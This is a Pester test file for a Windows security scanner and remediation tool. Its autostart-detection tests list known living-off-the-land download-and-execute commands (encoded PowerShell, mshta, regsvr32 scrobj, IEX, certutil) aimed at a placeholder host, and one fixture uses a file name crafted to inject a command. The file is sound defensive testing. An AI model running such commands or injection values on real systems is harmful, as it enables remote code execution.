# Pester 5+ tests for the Windows scripts. Run:  Invoke-Pester tests/windows -Output Detailed
# Fixtures are harmless fake files (zero-filled "MZ" stubs, a copy of cmd.exe); nothing is executed.
# Fix-state goes to a temp LOCALAPPDATA so the real one is untouched.

BeforeAll {
    $script:Win = Join-Path $PSScriptRoot '..\..\skills\pc-guardian\scripts\windows' | Resolve-Path
    $script:Tmp = Join-Path ([IO.Path]::GetTempPath()) ("pcg-test-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Force -Path $script:Tmp | Out-Null
    $script:OrigLocal = $env:LOCALAPPDATA
    $env:LOCALAPPDATA = Join-Path $script:Tmp 'localappdata'   # child processes inherit this
    New-Item -ItemType Directory -Force -Path $env:LOCALAPPDATA | Out-Null

    function Invoke-Script([string]$Name, [string[]]$ScriptArgs) {
        $out = & powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File (Join-Path $script:Win $Name) @ScriptArgs | Out-String
        $s = $out.IndexOf('{'); $e = $out.LastIndexOf('}')
        if ($s -lt 0) { throw "No JSON from $Name $($ScriptArgs -join ' '): $out" }
        return $out.Substring($s, $e - $s + 1) | ConvertFrom-Json
    }
    function New-Stub([string]$Path) {
        $bytes = [byte[]](0x4D, 0x5A) + (New-Object byte[] 510)
        [IO.File]::WriteAllBytes($Path, $bytes)
    }
}

AfterAll {
    $env:LOCALAPPDATA = $script:OrigLocal
    Remove-Item -LiteralPath $script:Tmp -Recurse -Force -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath 'HKCU:\Software\pc-guardian-test' -Recurse -Force -ErrorAction SilentlyContinue
}

Describe 'scan.ps1 -Path (fake samples)' {
    BeforeAll {
        $fx = Join-Path $script:Tmp 'fixtures'
        New-Item -ItemType Directory -Force -Path $fx | Out-Null
        Copy-Item "$env:SystemRoot\System32\cmd.exe" (Join-Path $fx 'svchost.exe')
        New-Stub (Join-Path $fx 'scvhost.exe')
        New-Stub (Join-Path $fx 'invoice.pdf.exe')
        New-Stub (Join-Path $fx 'ChromeSetup.exe')
        New-Stub (Join-Path $fx ('photo' + [char]0x202E + 'gpj.exe'))
        Set-Content -LiteralPath (Join-Path $fx 'update.hta') -Value '<html></html>'
        Set-Content -LiteralPath (Join-Path $fx 'notes.txt') -Value 'harmless'
        # A name chosen to break out of a single-quoted suggested_fix.
        $script:QuoteName = "o'neil'; Write-Output pwned; '" + [char]0x2019 + "x.pdf.exe"
        New-Stub (Join-Path $fx $script:QuoteName)
        $script:Fx = $fx
        $script:Report = Invoke-Script 'scan.ps1' @('-Path', $fx)
        $script:Titles = @($script:Report.findings | ForEach-Object { "$($_.severity)|$($_.title)" })
    }
    It 'flags a Windows system name outside the Windows folder' { $script:Titles -match "^high\|Windows system file name 'svchost.exe' outside" | Should -Not -BeNullOrEmpty }
    It 'flags a one-letter-off system name' { $script:Titles -match "^high\|Name 'scvhost.exe' imitates" | Should -Not -BeNullOrEmpty }
    It 'flags a double extension' { $script:Titles -match "^high\|Double file extension: 'invoice.pdf.exe'" | Should -Not -BeNullOrEmpty }
    It 'flags an unsigned file claiming a brand' { $script:Titles -match '^high\|Claims to be Google Chrome' | Should -Not -BeNullOrEmpty }
    It 'flags a right-to-left override name' { $script:Titles -match '^high\|File name uses a hidden right-to-left' | Should -Not -BeNullOrEmpty }
    It 'flags a risky script type' { $script:Titles -match "^medium\|Risky file type.*update.hta" | Should -Not -BeNullOrEmpty }
    It 'does not flag a plain text file' { $script:Titles -match 'notes.txt' | Should -BeNullOrEmpty }
    It 'follows the report schema' {
        $script:Report.meta.platform | Should -Be 'windows'
        $script:Report.meta.version | Should -Match '^\d+\.\d+\.\d+$'
        $script:Report.summary.high | Should -Be @($script:Report.findings | Where-Object severity -eq 'high').Count
        $script:Report.findings[0].id | Should -Be 'F001'
        foreach ($f in $script:Report.findings) {
            $f.severity | Should -BeIn @('high', 'medium', 'low', 'info')
            $f.title | Should -Not -BeNullOrEmpty
            $f.why | Should -Not -BeNullOrEmpty
        }
    }
    It 'quotes scanned names safely in suggested_fix' {
        $f = $script:Report.findings | Where-Object { $_.title -match 'neil' } | Select-Object -First 1
        $f | Should -Not -BeNullOrEmpty
        $tokens = $null; $errs = $null
        $ast = [Management.Automation.Language.Parser]::ParseInput($f.suggested_fix, [ref]$tokens, [ref]$errs)
        $errs.Count | Should -Be 0
        $ast.EndBlock.Statements.Count | Should -Be 1
        $cmd = @($ast.FindAll({ $args[0] -is [Management.Automation.Language.CommandAst] }, $true))
        $cmd.Count | Should -Be 1
        $path = $cmd[0].CommandElements | Where-Object { $_ -is [Management.Automation.Language.StringConstantExpressionAst] -and $_.Value -like '*neil*' }
        $path.Value | Should -Be (Join-Path $script:Fx $script:QuoteName)
    }
    It 'records SHA-256 evidence for flagged files' {
        $f = $script:Report.findings | Where-Object { $_.title -match 'invoice.pdf.exe' } | Select-Object -First 1
        $f.evidence.sha256 | Should -Match '^[0-9A-F]{64}$'
    }
}

Describe 'scan.ps1 options' {
    It 'accepts a comma-joined -Checks list (powershell -File style)' {
        $r = Invoke-Script 'scan.ps1' @('-Checks', 'hardening,defender')
        @($r.meta.checks) | Should -Be @('hardening', 'defender')
    }
    It 'rejects unknown checks' {
        { Invoke-Script 'scan.ps1' @('-Checks', 'nonsense') } | Should -Throw
    }
    It 'writes an HTML report with the data embedded' {
        $json = Join-Path $script:Tmp 'r.json'; $html = Join-Path $script:Tmp 'r.html'
        & powershell.exe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $script:Win 'scan.ps1') -Checks hardening -OutFile $json -Html $html | Out-Null
        Test-Path $json | Should -BeTrue
        $h = Get-Content -LiteralPath $html -Raw
        $h | Should -Not -Match ([regex]::Escape('/*__PCG_REPORT__*/null'))
        $h | Should -Match '"platform":\s*"windows"'
    }
}

Describe 'scan.ps1 autostart patterns' {
    BeforeAll {
        $ast = [Management.Automation.Language.Parser]::ParseFile((Join-Path $script:Win 'scan.ps1'), [ref]$null, [ref]$null)
        $ast.FindAll({ $args[0] -is [Management.Automation.Language.AssignmentStatementAst] -and $args[0].Left.Extent.Text -in '$LolStrong', '$LolWeak' }, $false) |
            ForEach-Object { . ([scriptblock]::Create($_.Extent.Text)) }
        $script:Strong = $LolStrong; $script:Weak = $LolWeak
    }
    It 'treats <cmd> as strong' -TestCases @(
        @{ cmd = 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA' }
        @{ cmd = 'mshta.exe http://example.invalid/a.hta' }
        @{ cmd = 'regsvr32 /s /n /u /i:http://example.invalid/a.sct scrobj.dll' }
        @{ cmd = 'powershell -c "IEX (iwr http://example.invalid)"' }
        @{ cmd = 'certutil -urlcache -f http://example.invalid/a.exe a.exe' }
    ) { param($cmd) ($script:Strong | Where-Object { $cmd -match $_.Rx }) | Should -Not -BeNullOrEmpty }
    It 'treats a script host as weak' { ($script:Weak | Where-Object { 'wscript.exe "C:\Users\a\AppData\Roaming\x.vbs"' -match $_.Rx }) | Should -Not -BeNullOrEmpty }
    It 'does not flag a normal browser autostart' {
        $c = '"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window'
        ($script:Strong + $script:Weak | Where-Object { $c -match $_.Rx }) | Should -BeNullOrEmpty
    }
}

Describe 'remediate.ps1' {
    It 'dry run changes nothing' {
        $f = Join-Path $script:Tmp 'dry.exe'; New-Stub $f
        $r = Invoke-Script 'remediate.ps1' @('-Action', 'Quarantine', '-Path', $f)
        $r.status | Should -Be 'dry-run'
        Test-Path -LiteralPath $f | Should -BeTrue
    }
    It 'quarantines and restores a file' {
        $f = Join-Path $script:Tmp 'bad.exe'; New-Stub $f
        $hash = (Get-FileHash -LiteralPath $f).Hash
        $q = Invoke-Script 'remediate.ps1' @('-Action', 'Quarantine', '-Path', $f, '-Confirmed')
        $q.status | Should -Be 'done'
        Test-Path -LiteralPath $f | Should -BeFalse
        $u = Invoke-Script 'remediate.ps1' @('-Action', 'Undo', '-Id', $q.data.id, '-Confirmed')
        $u.status | Should -Be 'done'
        (Get-FileHash -LiteralPath $f).Hash | Should -Be $hash
    }
    It 'removes and restores registry values, keeping their type' {
        $k = 'HKCU:\Software\pc-guardian-test'
        New-Item -Path $k -Force | Out-Null
        New-ItemProperty -Path $k -Name Exp -Value '%TEMP%\x.exe' -PropertyType ExpandString -Force | Out-Null
        New-ItemProperty -Path $k -Name Bin -Value ([byte[]](1, 2, 3)) -PropertyType Binary -Force | Out-Null
        New-ItemProperty -Path $k -Name Num -Value 7 -PropertyType DWord -Force | Out-Null
        $ids = foreach ($n in 'Exp', 'Bin', 'Num') {
            $r = Invoke-Script 'remediate.ps1' @('-Action', 'DisableRegValue', '-RegPath', $k, '-Name', $n, '-Confirmed')
            $r.status | Should -Be 'done'
            $r.data.id
        }
        @((Get-Item $k).GetValueNames()).Count | Should -Be 0
        foreach ($id in $ids) { (Invoke-Script 'remediate.ps1' @('-Action', 'Undo', '-Id', $id, '-Confirmed')).status | Should -Be 'done' }
        $key = Get-Item $k
        $key.GetValueKind('Exp') | Should -Be 'ExpandString'
        $key.GetValue('Exp', $null, 'DoNotExpandEnvironmentNames') | Should -Be '%TEMP%\x.exe'
        ($key.GetValue('Bin') -join ',') | Should -Be '1,2,3'
        $key.GetValue('Num') | Should -Be 7
    }
    It 'undo of SetRegValue on a new value removes it' {
        $k = 'HKCU:\Software\pc-guardian-test'
        $r = Invoke-Script 'remediate.ps1' @('-Action', 'SetRegValue', '-RegPath', $k, '-Name', 'New', '-Value', 'abc', '-Confirmed')
        (Get-ItemProperty $k).New | Should -Be 'abc'
        (Invoke-Script 'remediate.ps1' @('-Action', 'Undo', '-Id', $r.data.id, '-Confirmed')).status | Should -Be 'done'
        (Get-Item $k).GetValueNames() | Should -Not -Contain 'New'
    }
    It 'stops a process' {
        $p = Start-Process -FilePath ping.exe -ArgumentList '-n', '120', '127.0.0.1' -WindowStyle Hidden -PassThru
        (Invoke-Script 'remediate.ps1' @('-Action', 'StopProcess', '-ProcessId', $p.Id, '-Confirmed')).status | Should -Be 'done'
        Start-Sleep -Milliseconds 500
        Get-Process -Id $p.Id -ErrorAction SilentlyContinue | Should -BeNullOrEmpty
    }
    It 'logs confirmed actions and lists undo records' {
        Test-Path (Join-Path $env:LOCALAPPDATA 'pc-guardian\actions.log') | Should -BeTrue
        (Invoke-Script 'remediate.ps1' @('-Action', 'List')).status | Should -Be 'ok'
    }
    It 'returns an error result for an unknown undo id' {
        $r = Invoke-Script 'remediate.ps1' @('-Action', 'Undo', '-Id', 'nope', '-Confirmed')
        $r.status | Should -Be 'error'
    }
}

Describe 'reputation.ps1' {
    It 'dry run reports what would be sent' {
        $r = Invoke-Script 'reputation.ps1' @('-Sha256', ('A' * 64))
        $r.action | Should -Be 'reputation'
        $r.status | Should -Be 'dry-run'
        $r.data.hashes | Should -Contain ('A' * 64)
    }
    It 'rejects bad input with an error result' {
        (Invoke-Script 'reputation.ps1' @('-Sha256', 'xyz')).status | Should -Be 'error'
    }
}

Describe 'deep-scan.ps1' {
    # winget installs tools under the real LOCALAPPDATA, so use it here (these tests write no fix-state).
    BeforeAll { $script:TestLocal = $env:LOCALAPPDATA; $env:LOCALAPPDATA = $script:OrigLocal }
    AfterAll { $env:LOCALAPPDATA = $script:TestLocal }
    It 'install is a dry run without -Confirmed (or already installed; or a clear error without winget)' {
        $r = Invoke-Script 'deep-scan.ps1' @('-Tool', 'install', '-Package', 'yara')
        if (Get-Command winget -ErrorAction SilentlyContinue) { $r.status | Should -BeIn @('dry-run', 'ok') }
        else { $r.status | Should -Be 'error'; $r.message | Should -Match 'winget is not available' }   # e.g. Windows Server
    }
    It 'YARA finds a known marker through the scan list (when YARA is installed)' {
        $probe = Invoke-Script 'deep-scan.ps1' @('-Tool', 'yara', '-Path', $script:Tmp, '-Rules', 'C:\nonexistent.yar')
        if ($probe.status -eq 'missing') { Set-ItResult -Skipped -Because 'YARA is not installed'; return }
        $d = Join-Path $script:Tmp 'yara dir'; New-Item -ItemType Directory -Force -Path "$d\sub" | Out-Null
        Set-Content -LiteralPath "$d\rule.yar" -Value 'rule PCG_Test_Marker { strings: $a = "pc-guardian-yara-selftest" condition: $a }'
        Set-Content -LiteralPath "$d\sub\hit.txt" -Value 'xx pc-guardian-yara-selftest'
        Set-Content -LiteralPath "$d\skip.zip" -Value 'pc-guardian-yara-selftest'
        $r = Invoke-Script 'deep-scan.ps1' @('-Tool', 'yara', '-Path', $d, '-Rules', "$d\rule.yar")
        $r.status | Should -Be 'done'
        @($r.data.matches | Where-Object { $_.file -like '*hit.txt' }).Count | Should -Be 1
        @($r.data.matches | Where-Object { $_.file -like '*skip.zip' }).Count | Should -Be 0
    }
}

Describe 'pcg.cmd launcher' {
    BeforeAll {
        $script:Pcg = Join-Path $script:Win '..\..\pcg.cmd' | Resolve-Path
        $script:LFx = Join-Path $script:Tmp 'launcher'
        New-Item -ItemType Directory -Force -Path $script:LFx | Out-Null
        New-Stub (Join-Path $script:LFx 'invoice.pdf.exe')
        Set-Content -LiteralPath (Join-Path $script:LFx 'note.txt') -Value 'hello'
        function Invoke-Pcg([string[]]$PcgArgs) {
            $ErrorActionPreference = 'Continue'   # usage errors go to stderr; don't let PS 5.1 turn them into exceptions
            $out = & $script:Pcg @PcgArgs 2>$null | Out-String
            [pscustomobject]@{ Code = $LASTEXITCODE; Out = $out }
        }
    }
    It 'checks a folder with the same commands as pcg.sh' {
        $json = Join-Path $script:Tmp 'pcg-check.json'
        (Invoke-Pcg @('check', $script:LFx, '--out', $json)).Code | Should -Be 0
        $r = Get-Content -LiteralPath $json -Raw | ConvertFrom-Json
        @($r.findings | Where-Object { $_.title -like "Double file extension*invoice.pdf.exe*" }).Count | Should -Be 1
    }
    It 'maps --kebab-case options and actions to the PowerShell scripts' {
        $r = (Invoke-Pcg @('fix', 'stop-process', '--pid', "$PID")).Out | ConvertFrom-Json
        $r.action | Should -Be 'StopProcess'
        $r.status | Should -Be 'dry-run'
        (Invoke-Pcg @('scan', '--checks', 'hardening', '--recent-days', '7', '--out', (Join-Path $script:Tmp 'pcg-scan.json'))).Code | Should -Be 0
    }
    It 'keeps scanning past a file it cannot read (one bad file must not abort the scan)' {
        $dir = Join-Path $script:Tmp 'launcher-locked'
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        $locked = Join-Path $dir 'locked.exe'
        New-Stub $locked
        New-Stub (Join-Path $dir 'invoice.pdf.exe')
        $me = [Security.Principal.WindowsIdentity]::GetCurrent().User
        $acl = Get-Acl -LiteralPath $locked
        $acl.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule($me, 'Read', 'Deny')))
        Set-Acl -LiteralPath $locked -AclObject $acl
        try {
            $json = Join-Path $script:Tmp 'pcg-locked.json'
            (Invoke-Pcg @('check', $dir, '--out', $json)).Code | Should -Be 0
            $r = Get-Content -LiteralPath $json -Raw | ConvertFrom-Json
            @($r.findings | Where-Object { $_.title -like '*invoice.pdf.exe*' }).Count | Should -Be 1
        }
        finally {
            $acl = Get-Acl -LiteralPath $locked
            $acl.Access | Where-Object { $_.AccessControlType -eq 'Deny' } | ForEach-Object { [void]$acl.RemoveAccessRule($_) }
            Set-Acl -LiteralPath $locked -AclObject $acl
        }
    }
    It 'fails fast instead of prompting for a missing argument' {
        (Invoke-Pcg @('deep')).Code | Should -Be 2
        (Invoke-Pcg @('undo')).Code | Should -Be 2
        (Invoke-Pcg @('nonsense')).Code | Should -Be 2
    }
}
